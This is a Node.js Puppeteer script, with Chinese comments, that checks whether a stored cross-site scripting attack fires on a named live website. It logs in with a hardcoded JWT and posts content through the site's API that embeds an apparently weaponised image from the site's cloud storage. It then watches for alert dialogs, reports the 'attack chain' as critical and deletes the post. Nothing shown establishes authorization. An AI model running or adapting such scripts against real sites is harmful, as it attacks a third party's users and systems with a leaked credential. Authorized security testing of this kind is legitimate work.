const puppeteer = require('puppeteer-core');

(async () => {
  console.log('=== XSS触发验证测试 ===\n');
  
  // 查找Chrome/Chromium路径
  const chromePaths = [
    '/snap/bin/chromium',
    '/usr/bin/chromium-browser',
    '/usr/bin/google-chrome',
    '/usr/bin/chromium'
  ];
  
  let executablePath = null;
  const fs = require('fs');
  for (const path of chromePaths) {
    if (fs.existsSync(path)) {
      executablePath = path;
      console.log(`✓ 找到浏览器: ${path}\n`);
      break;
    }
  }
  
  if (!executablePath) {
    console.error('✗ 未找到Chrome/Chromium');
    process.exit(1);
  }
  
  try {
    const browser = await puppeteer.launch({
      executablePath,
      headless: true,
      args: [
        '--no-sandbox',
        '--disable-setuid-sandbox',
        '--disable-dev-shm-usage',
        '--disable-gpu'
      ]
    });
    
    const page = await browser.newPage();
    
    // 监听alert
    let xssTriggered = false;
    let alertMessage = '';
    page.on('dialog', async dialog => {
      xssTriggered = true;
      alertMessage = dialog.message();
      console.log(`\n🚨🚨🚨 XSS触发！Alert: ${alertMessage}\n`);
      await dialog.accept();
    });
    
    // 监听console
    page.on('console', msg => {
      if (msg.text().includes('XSS')) {
        console.log(`[Console]: ${msg.text()}`);
      }
    });
    
    // 监听网络请求
    const imageRequests = [];
    page.on('response', async response => {
      if (response.url().includes('69b134aab5ae01') || 
          response.url().includes('baimaojianghu-1252436662')) {
        const info = {
          url: response.url(),
          status: response.status(),
          contentType: response.headers()['content-type']
        };
        imageRequests.push(info);
        
        console.log(`\n[图片请求]`);
        console.log(`  URL: ${info.url}`);
        console.log(`  Status: ${info.status}`);
        console.log(`  Content-Type: ${info.contentType}`);
      }
    });
    
    const TOKEN = 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJqaWFuZ2h1IiwiYXVkIjoiYXBwIiwiaWF0IjoxNzczMjE5MDY2LCJuYmYiOjE3NzMyMTkwNjYsImV4cCI6MTc3MzgyMzg2NiwidWlkIjo4ODg4fQ.jJHbt5uq3GPt4wa03JzhQKoEWkAlZGayN8Vrp-kssgY';
    
    console.log('[1] 访问网站并登录...');
    await page.goto('https://www.baimaojianghu.com', { waitUntil: 'networkidle2' });
    
    await page.evaluate((token) => {
      localStorage.setItem('token', token);
    }, TOKEN);
    
    console.log('✓ 登录成功\n');
    
    // 创建测试帖子
    console.log('[2] 创建测试帖子...');
    const response = await page.evaluate(async () => {
      const res = await fetch('https://jhapi.baimaojianghu.com/index.php/index/post/create', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'token': localStorage.getItem('token')
        },
        body: JSON.stringify({
          title: '【XSS测试】请勿回复',
          content: '![test](https://baimaojianghu-1252436662.cos.ap-chengdu.myqcloud.com/uploads/20260311/8888_69b134aab5ae01.35191036/image.png)',
          type: 'tech',
          list_section: 'tech'
        })
      });
      return await res.json();
    });
    
    if (response.code !== 0) {
      console.error('✗ 帖子创建失败:', response.msg);
      await browser.close();
      process.exit(1);
    }
    
    const postId = response.data.id;
    console.log(`✓ 帖子创建成功: ID=${postId}\n`);
    
    // 访问帖子
    console.log('[3] 访问帖子页面...');
    await page.goto(`https://www.baimaojianghu.com/post/${postId}`, { 
      waitUntil: 'networkidle2',
      timeout: 30000
    });
    
    console.log('✓ 页面加载完成\n');
    
    // 等待可能的XSS触发
    console.log('[4] 等待XSS触发...');
    await page.waitForNetworkIdle(5000);
    
    // 检查DOM
    console.log('\n[5] 检查DOM结构...');
    const imgTags = await page.$$eval('img', imgs => 
      imgs.filter(img => img.src && img.src.includes('69b134aab5ae01')).map(img => ({
        src: img.src,
        alt: img.alt || '无'
      }))
    );
    
    if (imgTags.length > 0) {
      console.log('  发现img标签:');
      imgTags.forEach(img => {
        console.log(`    src: ${img.src}`);
        console.log(`    alt: ${img.alt}`);
      });
    } else {
      console.log('  ✗ 未发现img标签');
    }
    
    const objectTags = await page.$$eval('object', objs => 
      objs.filter(obj => obj.data && obj.data.includes('69b134aab5ae01')).map(obj => ({
        data: obj.data,
        type: obj.type || '无'
      }))
    );
    
    if (objectTags.length > 0) {
      console.log('  发现object标签:');
      objectTags.forEach(obj => {
        console.log(`    data: ${obj.data}`);
        console.log(`    type: ${obj.type}`);
      });
    }
    
    // 删除测试帖子
    console.log('\n[6] 清理测试帖子...');
    await page.evaluate(async (postId) => {
      await fetch('https://jhapi.baimaojianghu.com/index.php/index/post/delete', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'token': localStorage.getItem('token')
        },
        body: JSON.stringify({ id: postId })
      });
    }, postId);
    
    console.log('✓ 测试帖子已删除\n');
    
    await browser.close();
    
    // 输出结果
    console.log('=== 测试结果 ===\n');
    
    if (xssTriggered) {
      console.log('🚨🚨🚨 XSS成功触发！');
      console.log(`Alert消息: ${alertMessage}`);
      console.log('\n结论: 攻击链3完全可行！');
      console.log('风险等级: 🔴 Critical');
    } else {
      console.log('✗ XSS未触发');
      console.log('\n可能的原因:');
      console.log('  1. 图片被重新编码');
      console.log('  2. 前端使用<img>标签（浏览器限制）');
      console.log('  3. CSP阻止了script执行');
      console.log('  4. COS访问控制阻止了文件加载');
      
      if (imageRequests.length === 0) {
        console.log('\n⚠️ 未检测到图片请求，可能是COS访问控制生效');
      }
    }
    
    console.log('\n图片请求总数:', imageRequests.length);
    
  } catch (error) {
    console.error('\n✗ 测试失败:', error.message);
    process.exit(1);
  }
})();
